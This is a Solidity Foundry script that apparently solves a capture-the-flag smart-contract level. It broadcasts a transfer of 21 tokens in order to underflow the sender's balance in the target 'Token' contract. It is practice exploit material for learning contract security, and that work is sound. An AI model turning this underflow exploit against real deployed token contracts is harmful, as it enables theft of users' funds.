// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Script.sol";

interface IToken {
    function transfer(address _to, uint256 _value) external;
    function balanceOf(address _owner) external;
}

contract TokenSolve is Script {
    function run(address instance) external {
        uint256 pk = vm.envUint("PRIVATE_KEY");
        IToken level = IToken(instance);

        vm.startBroadcast(pk);
        level.transfer(instance, 21);
        vm.stopBroadcast();
    }
}
